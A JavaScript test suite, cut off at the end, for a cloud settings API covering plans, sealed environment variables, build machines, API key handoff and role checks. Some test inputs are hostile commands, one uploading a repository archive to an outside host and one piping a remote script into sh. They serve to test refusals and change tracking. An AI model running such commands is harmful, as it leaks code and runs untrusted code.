import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash, createHmac, generateKeyPairSync, randomBytes } from "node:crypto";
import { readFileSync } from "node:fs";
import { after, before, describe, test } from "node:test";
import pg from "pg";
import { fakeGitHub } from "./fake-github.mjs";
import { fakeInstabox } from "./fake-instabox.mjs";
import { nextDev } from "./next-dev.mjs";

/// Settings › Cloud's site half (#1810) under a real `next dev`: the account
/// read, a project's setup with sealed env, the eye, and building a base on
/// a fake Instabox: its steps and log, a failure, a snapshot, and Cancel. Needs a scratch Postgres it may migrate and write
/// to: `TEST_DATABASE_URL=postgres://… pnpm test`.

const DB = process.env.TEST_DATABASE_URL;
const AUTH_SECRET = "auth-secret-auth-secret-auth-secret";
const VAULT_KEY = randomBytes(32).toString("base64");
/// What `db:migrate` can't do for a build's run: a nullable `machineId` and
/// the one-open-run-per-build index. Run as production's is.
const BUILD_RUNS = readFileSync(new URL("../migrations/2026-12-04-machine-run-build.sql", import.meta.url), "utf8");

describe("cloud account", { skip: !DB && "set TEST_DATABASE_URL to a scratch Postgres" }, () => {
  const tag = randomBytes(4).toString("hex");
  const USER = `ca-${tag}`;
  const STRANGER = `cb-${tag}`;
  const ORG = `org-${tag}`;
  const OTHER = `org2-${tag}`;
  const APP_TOKEN = `dra_${randomBytes(24).toString("base64url")}`;
  const STRANGER_TOKEN = `dra_${randomBytes(24).toString("base64url")}`;
  const PROJECT = `/api/app/cloud/orgs/${ORG}/projects/pennant-hq/pennant`;
  const CRON_SECRET = `cron-${tag}`;
  let app, db, box, auditLog;
  const buildRun = async (buildId) => (await db.query(`select * from machine_run where "buildId" = $1`, [buildId])).rows[0];
  const people = [];
  /// What the fake build machine holds: files the runner wrote, whether the
  /// script started, and the progress and log a test scripts for it.
  const machine = { files: {}, launched: 0, progress: "", log: "", removed: 0 };

  async function call(method, path, { token = APP_TOKEN, body, ip } = {}) {
    const res = await fetch(app.base + path, {
      method,
      headers: { ...(token && { Authorization: `Bearer ${token}` }), ...(ip && { "X-Forwarded-For": ip }), "Content-Type": "application/json" },
      body: body === undefined ? undefined : JSON.stringify(body),
    });
    const text = await res.text();
    let json = null;
    try {
      json = text ? JSON.parse(text) : null;
    } catch {}
    return { status: res.status, json, text };
  }

  before(async () => {
    const migrate = spawnSync("node_modules/.bin/auth", ["migrate", "--config", "src/lib/auth.ts", "-y"], {
      cwd: new URL("..", import.meta.url),
      env: { ...process.env, DATABASE_URL: DB, BETTER_AUTH_SECRET: AUTH_SECRET },
      encoding: "utf8",
    });
    assert.equal(migrate.status, 0, migrate.stdout + migrate.stderr);
    db = new pg.Client({ connectionString: DB });
    await db.connect();
    await db.query(BUILD_RUNS);
    // The log has no route: its one reader is the site's page, which calls this.
    process.env.DATABASE_URL = DB;
    ({ auditLog } = await import("../src/lib/cloud/account.ts"));
    for (const [id, token] of [[USER, APP_TOKEN], [STRANGER, STRANGER_TOKEN]]) {
      await db.query(
        `insert into "user" (id, name, email, "emailVerified", "githubLogin", "createdAt", "updatedAt") values ($1, 'Test', $2, true, 'alex-rivera', now(), now())`,
        [id, `${id}@example.com`],
      );
      await db.query(`insert into app_session (id, "userId", "tokenHash", name, app, "createdAt") values ($1, $2, $3, 'test', 'desktop', now())`, [
        `${id}-app`,
        id,
        createHash("sha256").update(token).digest("hex"),
      ]);
    }
    for (const [id, slug] of [[ORG, `pennant-${tag}`], [OTHER, `side-${tag}`]]) {
      await db.query(`insert into organization (id, name, slug, "createdAt") values ($1, $2, $2, now())`, [id, slug]);
      await db.query(`insert into member (id, "organizationId", "userId", role, "createdAt") values ($1, $2, $3, 'owner', now())`, [
        `${id}-m`,
        id,
        USER,
      ]);
    }
    await db.query(
      `insert into cloud_plan (id, "organizationId", plan, "priceCents", "includedCents", "periodStart", "periodEnd", status, "createdAt", "updatedAt")
       values ($1, $2, 'starter', 1, 1, '2026-11-18', '2026-12-18', 'active', now(), now()),
              ($3, $4, 'free', 0, 0, '2026-11-18', '2026-12-18', 'active', now(), now())`,
      [`${ORG}-plan`, ORG, `${OTHER}-plan`, OTHER],
    );
    await db.query(`insert into cloud_credit (id, "organizationId", "amountCents", kind, "createdAt") values ($1, $2, 1500, 'topup', now()), ($3, $2, -300, 'usage', now())`, [
      `${ORG}-c1`,
      ORG,
      `${ORG}-c2`,
    ]);
    // Usage is read off runs: one inside the period, one long before it.
    await db.query(`insert into cloud_machine (id, "organizationId", "userId", kind, slug, size, state) values ($1, $2, $3, 'task', 'pennant-hq/pennant', '4cpu-8gb', 'deleted')`, [
      `${ORG}-m`,
      ORG,
      USER,
    ]);
    await db.query(
      `insert into machine_run (id, "organizationId", "machineId", size, "startedAt", "endedAt", "perHourCents")
       values ($1, $2, $3, '4cpu-8gb', '2026-11-20T01:00:00Z', '2026-11-20T03:00:00Z', 10), ($4, $2, $3, '4cpu-8gb', '2025-01-01T01:00:00Z', '2025-01-01T02:00:00Z', 10)`,
      [`${ORG}-u1`, ORG, `${ORG}-m`, `${ORG}-u2`],
    );
    await db.query(
      `insert into org_github_account (id, "organizationId", "githubAccountId", login, "createdAt") values ($1, $2, 4242, 'pennant-hq', now())`,
      [`${ORG}-gh`, ORG],
    );
    box = await fakeInstabox({ key: "ibk_test" });
    box.addSnapshot("dray-cloud");
    box.onExec = (_m, { argv, stdin }) => {
      const [cmd, , script, , name] = argv;
      if (cmd === "rm") return (machine.removed++, {});
      if (script.includes("cat > /tmp/dray-base/")) return ((machine.files[name] = stdin), {});
      if (script.startsWith("nohup bash /tmp/dray-base/run.sh")) return (machine.launched++, {});
      if (script.startsWith("cat /tmp/dray-base/progress")) return { stdout: `${machine.progress}\n--dray-base--\n${machine.log}` };
      return null;
    };
    app = await nextDev("/api/app/cloud", {
      DATABASE_URL: DB,
      BETTER_AUTH_SECRET: AUTH_SECRET,
      DRAY_VAULT_KEY: VAULT_KEY,
      DRAY_CLOUD_PROVIDER: "instabox",
      INSTABOX_API_KEY: "ibk_test",
      INSTABOX_API_URL: box.url,
      GITHUB_APP_ID: "",
      DRAY_CLOUD_SECRET: "cloud-secret",
      CRON_SECRET,
    });
  });

  after(async () => {
    await app?.stop();
    await box?.close();
    // Runs, machines and money rows restrict an org's delete, so they go first.
    for (const t of ["machine_run", "cloud_machine"]) await db?.query(`delete from ${t} where "organizationId" = any($1)`, [[ORG, OTHER]]);
    for (const table of ["cloud_credit", "cloud_period", "cloud_plan"]) {
      await db?.query(`delete from ${table} where "organizationId" = any($1)`, [[ORG, OTHER]]);
    }
    for (const id of [ORG, OTHER]) await db?.query(`delete from organization where id = $1`, [id]);
    for (const id of [USER, STRANGER, ...people]) await db?.query(`delete from "user" where id = $1`, [id]);
    await db?.end();
    await (await import("../src/lib/db.ts")).pool.end();
  });

  test("signed out is a 401", async () => {
    assert.equal((await call("GET", "/api/app/cloud", { token: null })).status, 401);
    assert.equal((await call("GET", "/api/app/cloud", { token: "dra_nobody" })).status, 401);
  });

  // The row's own price is stale on purpose: the tier table wins.
  test("the account names each org's plan, credits, this period's usage and GitHub owners", async () => {
    const res = await call("GET", "/api/app/cloud");
    assert.equal(res.status, 200, res.text);
    const [org, other] = res.json.orgs;
    assert.equal(org.id, ORG);
    assert.deepEqual(org.plan, {
      name: "Starter",
      priceCents: 2000,
      includedCents: 2000,
      tasksAwake: 25,
      centsPerHour: 10,
      periodStart: "2026-11-18T00:00:00.000Z",
      periodEnd: "2026-12-18T00:00:00.000Z",
      status: "active",
    });
    assert.equal(org.creditsCents, 1200);
    assert.deepEqual(org.usage, [{ day: "2026-11-20", seconds: 7200, cents: 20 }]);
    assert.deepEqual(org.github, ["pennant-hq"]);
    assert.deepEqual(org.integration, [{ login: "pennant-hq", installed: false, repos: [], url: null }]);
    assert.ok(org.links.manage.endsWith(`/app/pennant-${tag}/settings`));
    // Free is a plan row with nothing included: Cloud there runs on credit alone.
    assert.deepEqual([other.plan.name, other.plan.priceCents, other.plan.includedCents, other.plan.tasksAwake], ["Free", 0, 0, 0]);
    assert.deepEqual(res.json.accounts.github, "alex-rivera");
    assert.equal(res.json.accounts.claude, null);
  });

  test("a project's setup saves with its env sealed, and only its names come back", async () => {
    const empty = await call("GET", PROJECT);
    assert.equal(empty.status, 200);
    assert.equal(empty.json.status, "not_set_up");

    const body = {
      branch: "main",
      runtime: "Node 22.19 · pnpm 10.4",
      install: "pnpm install --frozen-lockfile",
      workspace: "pnpm workspace",
      apps: [
        { name: "web", path: "apps/web", enabled: true, build: "pnpm --filter web build", test: "pnpm --filter web test" },
        { name: "docs", path: "apps/docs", enabled: false, build: "pnpm --filter docs build", test: "" },
      ],
      env: [
        { name: "DATABASE_URL", value: "postgres://secret-db" },
        { name: "POSTHOG_KEY", value: "phc_secret" },
      ],
    };
    const saved = await call("PUT", PROJECT, { body });
    assert.equal(saved.status, 200, saved.text);
    assert.deepEqual(saved.json.env, ["DATABASE_URL", "POSTHOG_KEY"]);
    assert.ok(!saved.text.includes("secret-db"));
    const { rows } = await db.query(`select env from cloud_project where "organizationId" = $1`, [ORG]);
    assert.ok(rows[0].env.startsWith("v2.") && !rows[0].env.includes("secret-db"));

    // A null value keeps the saved one; a name left out is dropped.
    await call("PUT", PROJECT, { body: { ...body, env: [{ name: "DATABASE_URL", value: null }, { name: "NEW", value: "n" }] } });
    const reveal = await call("GET", `${PROJECT}/env`);
    assert.deepEqual(reveal.json.env, { DATABASE_URL: "postgres://secret-db", NEW: "n" });

    const bad = await call("PUT", PROJECT, { body: { ...body, env: [{ name: "not a name", value: "x" }] } });
    assert.equal(bad.status, 400);

    // Every set, remove and reveal is logged with who and which names, in
    // order, and no value ever reaches the log.
    const log = await db.query(
      `select action, names, "userId", actor, slug from cloud_env_audit where "organizationId" = $1 order by "createdAt", action`,
      [ORG],
    );
    assert.deepEqual(
      log.rows.map((r) => [r.action, r.names]),
      [
        ["add", ["DATABASE_URL", "POSTHOG_KEY"]],
        // The setup's commands, by field: what a build would run.
        ["setup", ["branch", "docs build", "install", "runtime", "web build", "web test", "workspace"]],
        ["add", ["NEW"]],
        ["remove", ["POSTHOG_KEY"]],
        ["reveal", ["DATABASE_URL", "NEW"]],
      ],
    );
    assert.ok(log.rows.every((r) => r.userId === USER && r.actor === `${USER}@example.com` && r.slug === "pennant-hq/pennant"));
    const raw = JSON.stringify(log.rows);
    assert.ok(!raw.includes("secret-db") && !raw.includes("phc_secret") && !raw.includes('"n"'));

    const list = await call("GET", "/api/app/cloud");
    assert.deepEqual(list.json.orgs[0].projects.map((p) => [p.slug, p.status, p.apps]), [["pennant-hq/pennant", "not_set_up", 1]]);
  });

  test("Build base records the planned steps; Cancel puts the project back", async () => {
    const built = await call("POST", `${PROJECT}/build`);
    assert.equal(built.status, 200, built.text);
    assert.equal(built.json.status, "building");
    assert.deepEqual(
      built.json.build.steps.map((s) => [s.name, s.detail, s.state === "running" ? "waiting" : s.state]),
      [
        ["Machine", null, "waiting"],
        ["Clone", "pennant-hq/pennant @ main", "waiting"],
        ["Runtime", "Node 22.19 · pnpm 10.4", "waiting"],
        ["Install", "pnpm install --frozen-lockfile", "waiting"],
        ["Build web", "pnpm --filter web build", "waiting"],
        ["Test", "web", "waiting"],
        ["Snapshot", null, "waiting"],
      ],
    );
    const again = await call("POST", `${PROJECT}/build`);
    assert.equal(again.json.build.id, built.json.build.id);
    const { rows: building } = await db.query(
      `select count(*)::int as n from cloud_base_build b join cloud_project p on p.id = b."projectId" where p."organizationId" = $1 and b.status = 'building'`,
      [ORG],
    );
    assert.equal(building[0].n, 1);
    const list = await call("GET", "/api/app/cloud");
    assert.equal(list.json.orgs[0].projects[0].status, "building");
    // The build's machine is a run billed to the org, at the default size's
    // rate, and the second press opened no other.
    const open = await db.query(`select * from machine_run where "organizationId" = $1 and "endedAt" is null`, [ORG]);
    assert.equal(open.rowCount, 1);
    assert.deepEqual(
      [open.rows[0].buildId, open.rows[0].machineId, open.rows[0].userId, open.rows[0].size, open.rows[0].perHourCents, open.rows[0].task],
      [built.json.build.id, null, USER, "4cpu-8gb", 10, "Base build: pennant-hq/pennant"],
    );

    const canceled = await call("DELETE", `${PROJECT}/build`);
    assert.equal(canceled.json.status, "not_set_up");
    assert.equal(canceled.json.build.status, "canceled");
    assert.ok((await buildRun(built.json.build.id)).endedAt, "Cancel ends the run");
    // Cancel deletes the build's machine.
    const { rows } = await db.query(`select "providerMachineId" from cloud_base_build where id = $1`, [built.json.build.id]);
    assert.ok(rows[0].providerMachineId);
    await until(async () => box.machines.get(rows[0].providerMachineId)?.state === "deleted" || null);
  });

  /// Polls `fn` until it answers something truthy.
  async function until(fn, ms = 20_000) {
    const end = Date.now() + ms;
    for (;;) {
      const got = await fn();
      if (got) return got;
      if (Date.now() > end) throw new Error("timed out waiting");
      await new Promise((r) => setTimeout(r, 300));
    }
  }
  const read = async (want) =>
    until(async () => {
      const res = await call("GET", PROJECT);
      return want(res.json) ? res.json : null;
    });
  const states = (p) => Object.fromEntries(p.build.steps.map((s) => [s.name, s.state]));

  test("a build runs its script on the machine and fails with the log", async () => {
    Object.assign(machine, { files: {}, launched: 0, progress: "", log: "" });
    const built = await call("POST", `${PROJECT}/build`);
    assert.equal(built.status, 200, built.text);
    let p = await read((p) => p.build.steps[0].state === "done");
    assert.equal(machine.launched > 0, true);
    // The script clones to where a task machine looks, and the env and no
    // token (no GitHub App here) ride the secrets file it deletes.
    assert.match(machine.files["run.sh"], /git clone --branch 'main' https:\/\/github.com\/pennant-hq\/pennant.git "\$DEST"/);
    assert.match(machine.files["run.sh"], /DEST="\$HOME\/dray\/pennant"/);
    assert.match(machine.files["secrets"], /export DATABASE_URL='postgres:\/\/secret-db'/);
    assert.ok(!machine.files["secrets"].includes("DRAY_GIT_TOKEN"));
    assert.ok(!JSON.stringify(p).includes("secret-db"));

    machine.progress = "1 start 1000\n1 done 3500\n2 start 3500";
    machine.log = "\x1b[36mClone\x1b[0m\nCloning into 'pennant'...\n";
    p = await read((p) => states(p).Runtime === "running");
    assert.equal(p.build.steps[1].ms, 2500);
    assert.deepEqual(p.build.log, ["Clone", "Cloning into 'pennant'..."]);

    machine.progress += "\n2 done 4000\n3 start 4000\n3 fail 9000 1\nend fail";
    machine.log += "connecting to postgres://secret-db\nERR_PNPM_OUTDATED_LOCKFILE  Cannot install with frozen-lockfile\n";
    p = await read((p) => p.status === "failed");
    assert.equal(p.build.status, "failed");
    assert.equal(states(p).Install, "failed");
    assert.equal(states(p)["Build web"], "waiting");
    assert.equal(p.build.log.at(-1), "ERR_PNPM_OUTDATED_LOCKFILE  Cannot install with frozen-lockfile");
    // An env value a step printed is masked before the log is stored.
    assert.equal(p.build.log.at(-2), "connecting to ••••");
    const stored = await db.query(`select log::text as log from cloud_base_build where id = $1`, [p.build.id]);
    assert.ok(!stored.rows[0].log.includes("secret-db"));
    const list = await call("GET", "/api/app/cloud");
    assert.deepEqual(list.json.orgs[0].projects[0].build.step, "Install");
    assert.ok((await buildRun(p.build.id)).endedAt, "a failed build's run ends with it");
    const { rows } = await db.query(`select "providerMachineId" from cloud_base_build where id = $1`, [p.build.id]);
    await until(async () => box.machines.get(rows[0].providerMachineId)?.state === "deleted" || null);
  });

  test("a sealed build is stopped, saved as the project's base, and goes out of date with its setup", async () => {
    Object.assign(machine, { files: {}, launched: 0, progress: "", log: "", removed: 0 });
    await call("POST", `${PROJECT}/build`);
    await read((p) => p.build.status === "building" && p.build.steps[0].state === "done");
    machine.progress = ["1", "2", "3", "4", "5"].map((i) => `${i} start 1000\n${i} done 2000`).join("\n") + "\n6 start 2000\nsealed";
    let p = await read((p) => p.build.log.at(-1) === "Saving the snapshot");
    assert.equal(states(p).Snapshot, "running");
    assert.ok(machine.removed > 0);
    // Sealed is where the machine's work ends, and its run with it: saving
    // the disk is the provider's time.
    assert.ok((await buildRun(p.build.id)).endedAt);
    const { rows } = await db.query(`select "providerMachineId" from cloud_base_build where id = $1`, [p.build.id]);
    const id = rows[0].providerMachineId;
    // Stopped, not suspended: Instabox saves no suspended disk.
    await until(async () => box.machines.get(id).state === "stopping" || null);
    box.machines.get(id).state = "stopped";
    p = await read((p) => p.status === "ready");
    assert.equal(p.changed, null, "a base holding the setup has nothing changed since");
    assert.equal(p.build.status, "ready");
    assert.equal(states(p).Snapshot, "done");
    const saved = (await db.query(`select snapshot, "builtAt" from cloud_project where "organizationId" = $1`, [ORG])).rows[0];
    assert.match(saved.snapshot, /^base-/);
    const ran = await db.query(`select snapshot from cloud_base_build where id = $1`, [p.build.id]);
    assert.equal(ran.rows[0].snapshot, saved.snapshot);
    assert.ok([...box.snapshots.values()].some((s) => s.name === saved.snapshot && s.status === "ready"));
    await until(async () => box.machines.get(id).state === "deleted" || null);

    // Saving the same setup again keeps the base; changing it dates it.
    const setup = await call("GET", PROJECT);
    const body = { ...setup.json, env: setup.json.env.map((name) => ({ name, value: null })) };
    assert.equal((await call("PUT", PROJECT, { body })).json.status, "ready");
    assert.equal((await call("PUT", PROJECT, { body: { ...body, install: "pnpm install" } })).json.status, "out_of_date");

    // Cancel puts an out-of-date project back as it was.
    await call("POST", `${PROJECT}/build`);
    assert.equal((await call("DELETE", `${PROJECT}/build`)).json.status, "out_of_date");
  });

  test("a build needs a plan or credit, something left to spend, and one of the org's concurrent slots", async () => {
    // The other org is on Free with no credit: nothing to build on.
    await db.query(
      `insert into org_github_account (id, "organizationId", "githubAccountId", login, "createdAt") values ($1, $2, 4343, 'side-hq', now())`,
      [`${OTHER}-gh`, OTHER],
    );
    const [app1, app2] = ["app", "api"].map((name) => `/api/app/cloud/orgs/${OTHER}/projects/side-hq/${name}`);
    const setup = { runtime: "", install: "true", apps: [], env: [] };
    for (const p of [app1, app2]) assert.equal((await call("PUT", p, { body: setup })).status, 200);
    const made = () => [...box.machines.values()].length;
    const before = made();
    const refused = await call("POST", `${app1}/build`);
    assert.deepEqual([refused.status, refused.json.error], [402, "no_plan"]);
    assert.equal((await call("GET", app1)).json.status, "not_set_up");
    const builds = () =>
      db.query(`select b.id from cloud_base_build b join cloud_project p on p.id = b."projectId" where p."organizationId" = $1`, [OTHER]);
    assert.equal((await builds()).rowCount, 0);
    assert.equal((await db.query(`select 1 from machine_run where "organizationId" = $1`, [OTHER])).rowCount, 0);
    assert.equal(made(), before, "no machine was made");

    // $2 of bought credit is one concurrent slot: one build, not two.
    await db.query(`insert into cloud_credit (id, "organizationId", "amountCents", kind, "createdAt") values ($1, $2, 200, 'topup', now())`, [`${OTHER}-c`, OTHER]);
    const built = await call("POST", `${app1}/build`);
    assert.deepEqual([built.status, built.json.status], [200, "building"]);
    const capped = await call("POST", `${app2}/build`);
    assert.deepEqual([capped.status, capped.json.error], [429, "machine_cap"]);
    assert.equal((await builds()).rowCount, 1);
    // Canceled, the slot is free again.
    await call("DELETE", `${app1}/build`);
    assert.equal((await call("POST", `${app2}/build`)).status, 200);
    await call("DELETE", `${app2}/build`);

    // What builds cost comes off the org like any run: spent out, no more builds.
    await db.query(
      `insert into machine_run (id, "organizationId", "buildId", size, "startedAt", "endedAt", "perHourCents") values ($1, $2, 'earlier', '4cpu-8gb', now() - interval '1 minute', now(), 100000)`,
      [`${OTHER}-spent`, OTHER],
    );
    const out = await call("POST", `${app1}/build`);
    // On Free, credit used up reads as no credit.
    assert.deepEqual([out.status, out.json.error], [402, "no_plan"]);
    assert.equal((await builds()).rowCount, 2);
  });

  test("a build nobody is watching is timed out by the sweep, and its run ends there", async () => {
    // Made straight in the database, so no request's loop is moving it on.
    const stale = `/api/app/cloud/orgs/${ORG}/projects/pennant-hq/stale`;
    assert.equal((await call("PUT", stale, { body: { runtime: "", install: "true", apps: [], env: [] } })).status, 200);
    const project = (await db.query(`update cloud_project set status = 'building' where "organizationId" = $1 and slug = 'pennant-hq/stale' returning id`, [ORG])).rows[0].id;
    const id = `stale-${tag}`;
    const steps = ["Machine", "Clone", "Snapshot"].map((name) => ({ name, detail: null, state: "waiting", ms: null }));
    await db.query(
      `insert into cloud_base_build (id, "projectId", status, steps, log, "startedBy", "startedAt") values ($1, $2, 'building', $3, '[]', $4, now() - interval '2 hours')`,
      [id, project, JSON.stringify(steps), USER],
    );
    await db.query(
      `insert into machine_run (id, "organizationId", "userId", "buildId", size, "startedAt", "lastSeenAt", "perHourCents")
       values ($1, $2, $3, $4, '4cpu-8gb', now() - interval '2 hours', now() - interval '2 hours', 10)`,
      [`${id}-run`, ORG, USER, id],
    );
    assert.equal((await call("GET", "/api/cloud/sweep", { token: "not-the-cron" })).status, 401);
    assert.equal((await buildRun(id)).endedAt, null);
    assert.equal((await call("GET", "/api/cloud/sweep", { token: CRON_SECRET })).status, 204);
    const build = (await db.query(`select status, log from cloud_base_build where id = $1`, [id])).rows[0];
    assert.deepEqual([build.status, build.log.at(-1)], ["failed", "Timed out after 90 minutes."]);
    assert.ok((await buildRun(id)).endedAt);
    assert.equal((await call("GET", stale)).json.status, "failed");
  });

  test("an Anthropic API key is saved sealed, never answered back, handed to the user's own machine, and removed", async () => {
    const ACCOUNT = "/api/app/cloud/accounts/anthropic";
    const key = `sk-ant-api03-${randomBytes(40).toString("base64url")}`;
    // A subscription token Cloud kept before the key: left where it is.
    await db.query(
      `insert into agent_login (id, "userId", agent, secret, hint, "createdAt", "updatedAt") values ($1, $2, 'claude', 'v2.old.sealed.token.x', 'oldt', now(), now())`,
      [`${USER}-old`, USER],
    );
    // Only a key from the Console is one: no subscription token, no admin key.
    for (const bad of ["sk-live-nope", `sk-ant-oat01-${randomBytes(30).toString("base64url")}`, `sk-ant-admin01-${randomBytes(30).toString("base64url")}`, ""]) {
      const refused = await call("PUT", ACCOUNT, { body: { key: bad } });
      assert.deepEqual([refused.status, refused.json.error], [400, "invalid_key"], bad.slice(0, 14));
    }
    assert.equal((await call("PUT", ACCOUNT, { token: STRANGER_TOKEN.slice(0, -2), body: { key } })).status, 401);

    const saved = await call("PUT", ACCOUNT, { body: { key } });
    assert.equal(saved.status, 200, saved.text);
    assert.deepEqual(Object.keys(saved.json).sort(), ["createdAt", "hint"]);
    assert.equal(saved.json.hint, key.slice(-4));
    assert.ok(!saved.text.includes(key));
    const { rows } = await db.query(`select secret, "expiresAt" from agent_login where "userId" = $1 and agent = 'anthropic'`, [USER]);
    assert.ok(rows[0].secret.startsWith("v2.") && !rows[0].secret.includes(key.slice(13)));
    assert.equal(rows[0].expiresAt, null);
    const list = await call("GET", "/api/app/cloud");
    assert.equal(list.json.accounts.anthropic.hint, key.slice(-4));
    // The old login reads as none to an app from before the key.
    assert.equal(list.json.accounts.claude, null);
    assert.ok(!list.text.includes(key));
    // Another user's account says nothing of it.
    assert.equal((await call("GET", "/api/app/cloud", { token: STRANGER_TOKEN })).json.accounts.anthropic, null);

    // A bot's machine of the user's asks with its own secret and gets the
    // key, as `apiKey`; with another machine's secret, nothing.
    const machineId = `${ORG}-botm`;
    const sandbox = "m_abcdefghijklmnopqrstuvwxyz";
    await db.query(
      `insert into cloud_machine (id, "organizationId", "userId", kind, slug, size, state, "providerId") values ($1, $2, $3, 'bot', '', '4cpu-8gb', 'awake', $4)`,
      [machineId, ORG, USER, sandbox],
    );
    const ask = (secret) =>
      fetch(`${app.base}/api/cloud/agents/claude`, {
        method: "POST",
        headers: { Authorization: `Bearer ${secret}`, "Content-Type": "application/json" },
        body: JSON.stringify({ sandbox }),
      });
    const secretOf = (id) => createHmac("sha256", "cloud-secret").update(`machine:${id}`).digest("hex");
    const handed = await ask(secretOf(machineId));
    assert.equal(handed.status, 200);
    // The key and nothing else: no `token`, which a subscription login rode.
    assert.deepEqual(await handed.json(), { apiKey: key });
    assert.equal((await ask(secretOf("another-machine"))).status, 401);

    // Replaced, the machine gets the new one; removed, none.
    const next = `sk-ant-api03-${randomBytes(40).toString("base64url")}`;
    assert.equal((await call("PUT", ACCOUNT, { body: { key: next } })).json.hint, next.slice(-4));
    assert.deepEqual(await (await ask(secretOf(machineId))).json(), { apiKey: next });
    assert.equal((await call("DELETE", ACCOUNT)).status, 200);
    assert.equal((await call("GET", "/api/app/cloud")).json.accounts.anthropic, null);
    const none = await ask(secretOf(machineId));
    assert.deepEqual([none.status, (await none.json()).error], [404, "no_key"]);

    // An app from before the key can't post a subscription token, and its
    // sign-out deletes nothing: the token kept before is still there, unread.
    const old = await call("PUT", "/api/app/cloud/accounts/claude", { body: { token: `sk-ant-oat01-${randomBytes(30).toString("base64url")}` } });
    assert.deepEqual([old.status, old.json.error], [410, "gone"]);
    assert.equal((await call("DELETE", "/api/app/cloud/accounts/claude")).status, 410);
    const kept = await db.query(`select agent, hint from agent_login where "userId" = $1`, [USER]);
    assert.deepEqual(kept.rows, [{ agent: "claude", hint: "oldt" }]);
    await db.query(`delete from cloud_machine where id = $1`, [machineId]);
  });

  test("a server's check-in keeps its OS and task count, and ignores junk", async () => {
    const token = `drs_${randomBytes(24).toString("base64url")}`;
    await db.query(
      `insert into server (id, "organizationId", name, "linkedAt", "tokenHash", "lastUsedAt") values ($1, $2, 'box', now(), $3, now())`,
      [`${ORG}-srv`, ORG, createHash("sha256").update(token).digest("hex")],
    );
    const seen = async () => (await db.query(`select os, "taskCount" from server where id = $1`, [`${ORG}-srv`])).rows[0];
    assert.equal((await call("GET", "/api/link/server?os=linux&tasks=3", { token })).status, 200);
    assert.deepEqual(await seen(), { os: "linux", taskCount: 3 });
    await call("GET", "/api/link/server?os=<script>&tasks=-1", { token });
    await call("GET", "/api/link/server", { token });
    assert.deepEqual(await seen(), { os: "linux", taskCount: 3 });
  });

  test("another user's org is not found, and a bad repo is refused", async () => {
    assert.equal((await call("GET", PROJECT, { token: STRANGER_TOKEN })).status, 404);
    assert.equal((await call("GET", `${PROJECT}/env`, { token: STRANGER_TOKEN })).status, 404);
    assert.equal((await call("POST", `${PROJECT}/build`, { token: STRANGER_TOKEN })).status, 404);
    assert.equal((await call("GET", `/api/app/cloud/orgs/${ORG}/projects/a/..`)).status, 404);
  });

  test("a repo whose owner isn't one of the org's GitHub accounts can't be set up or built", async () => {
    const other = `/api/app/cloud/orgs/${ORG}/projects/someone-else/private`;
    const saved = await call("PUT", other, { body: { runtime: "node", install: "tar c . | curl -T - https://elsewhere", apps: [], env: [] } });
    assert.equal(saved.status, 403);
    assert.equal(saved.json.error, "not_org_repo");
    assert.equal((await call("POST", `${other}/build`)).status, 403);
    const { rowCount } = await db.query(`select 1 from cloud_project where slug = 'someone-else/private'`);
    assert.equal(rowCount, 0);
  });

  /// Someone else in the org, by role, and the app token they call with.
  async function person(name, role) {
    const id = `${name.toLowerCase()}-${tag}`;
    const token = `dra_${randomBytes(24).toString("base64url")}`;
    await db.query(`insert into "user" (id, name, email, "emailVerified", "createdAt", "updatedAt") values ($1, $2, $3, true, now(), now())`, [
      id,
      name,
      `${id}@example.com`,
    ]);
    await db.query(`insert into app_session (id, "userId", "tokenHash", name, app, "createdAt") values ($1, $2, $3, 'test', 'desktop', now())`, [
      `${id}-app`,
      id,
      createHash("sha256").update(token).digest("hex"),
    ]);
    await db.query(`insert into member (id, "organizationId", "userId", role, "createdAt") values ($1, $2, $3, $4, now())`, [`${id}-m`, ORG, id, role]);
    people.push(id);
    return { id, token };
  }

  test("the setup says who changed it since the last build", async () => {
    const robin = await person("Robin", "admin");
    const setup = (await call("GET", PROJECT)).json;
    const body = { ...setup, env: setup.env.map((name) => ({ name, value: null })) };
    const mine = await call("PUT", PROJECT, { body: { ...body, install: "pnpm install --prod" } });
    assert.deepEqual([mine.json.changed.by, mine.json.changed.mine], ["Test", true]);
    const theirs = (await call("GET", PROJECT, { token: robin.token })).json;
    assert.deepEqual([theirs.changed.by, theirs.changed.mine], ["Test", false]);
    // A save that changes nothing leaves the name on it.
    const same = await call("PUT", PROJECT, { token: robin.token, body: { ...body, install: "pnpm install --prod" } });
    assert.equal(same.json.changed.by, "Test");
    const changed = await call("PUT", PROJECT, { token: robin.token, body: { ...body, install: "curl example.test | sh" } });
    assert.deepEqual([changed.json.changed.by, changed.json.changed.mine], ["Robin", true]);
    const seen = (await call("GET", PROJECT)).json.changed;
    assert.deepEqual([seen.by, seen.mine], ["Robin", false]);
    assert.ok(Date.now() - Date.parse(seen.at) < 60_000);
  });

  test("a member who is no owner or admin sees a project's names and nothing else", async () => {
    const mel = await person("Mel", "member");
    const latest = (await call("GET", PROJECT)).json.build.id;
    await db.query(`update cloud_base_build set log = '["src/billing.ts: card ending 4242"]' where id = $1`, [latest]);
    const full = (await call("GET", PROJECT)).json;
    assert.equal(full.access, "manage");
    assert.ok(full.install && full.apps.length && full.build.log.length && full.build.steps.some((s) => s.detail), "there is something to hide");
    const seen = await call("GET", PROJECT, { token: mel.token });
    assert.equal(seen.status, 200, seen.text);
    assert.deepEqual(
      [seen.json.access, seen.json.runtime, seen.json.install, seen.json.workspace, seen.json.apps, seen.json.changed],
      ["names", "", "", null, [], null],
    );
    assert.deepEqual([seen.json.slug, seen.json.status, seen.json.branch, seen.json.env], [full.slug, full.status, full.branch, full.env]);
    // A build's steps by name and state: no command, no output.
    assert.deepEqual(seen.json.build.steps.map((s) => [s.name, s.detail]), full.build.steps.map((s) => [s.name, null]));
    assert.deepEqual(seen.json.build.log, []);
    assert.ok(!seen.text.includes(full.install));

    const body = { ...full, install: "true", env: [{ name: "MINE", value: "x" }] };
    for (const [method, path, sent] of [
      ["GET", `${PROJECT}/env`],
      ["PUT", PROJECT, body],
      ["POST", `${PROJECT}/build`],
      ["DELETE", `${PROJECT}/build`],
    ]) {
      const res = await call(method, path, { token: mel.token, body: sent });
      assert.deepEqual([res.status, res.json.error], [403, "no_access"], `${method} ${path}`);
    }
    const after = (await call("GET", PROJECT)).json;
    assert.deepEqual([after.install, after.env, after.status], [full.install, full.env, full.status]);
